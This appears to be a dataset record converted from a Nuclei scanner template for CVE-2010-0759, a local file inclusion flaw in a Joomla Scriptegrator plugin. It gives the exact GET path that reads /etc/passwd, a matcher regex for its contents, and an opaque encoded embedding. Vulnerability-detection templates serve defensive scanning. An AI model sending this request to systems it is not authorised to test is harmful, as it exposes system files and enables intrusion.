# Slot: 0439afbbb83ab9bb
## Domain
security/nuclei/high

## Invariant
Joomla! Plugin Core Design Scriptegrator - Local File Inclusion

## Context
tags: cve, cve2010, joomla, lfi, plugin, edb, greatjoomla, vuln, vkev
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-0759.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/plugins/system/cdscriptegrator/libraries/highslide/js/jsloader.php?files[]=/etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
5uz5+hvx/gj48QwKA/sIAe4a/O0OAhv27QT98QHEE/f8AgkF9f34AgX68P3r8Qz/+v0U6PwD++wYFvoJAxHGFgII8vLxBfP+BB4ICQUH8f4A/AP8ARsKDw4D+uoXAvAHBvbxf+cB/vANAv0BFAAGBfvjA+H9/v0FDAIWBQYLABITGgATBP4A/PIPCgIEAe/4/xXmCv3t9hfgGPcNAwb7DP/lBDDt1uoKBwD5CQL2/g75KQUK+gHwEvf0//f1COr89QUWBfj6BekoFfwP4vwA8AH88BAQCeEP4Q8gBfMC+IkI/AL06ggP7QETDOft8QYY7t4MDP7uBRQBLwcO8BEi/twJ6v0TEhYHAwPeCvYFAAPs/P3/FxL29PH5ChL+Ae4HBBH9IfX/HAf3AgzxAQEP/fgF/voL//kU+ALz8PoQ/aQGFQf7/ALa+AgEDfkH/QkOEBr0/AdFB+oH+fMF9vQIJgYOAP8G//fsEfT+9eL/+QL3BgD//RcKCvL3BAv2Fhjs

## Metadata
- source: marked
- severity: high
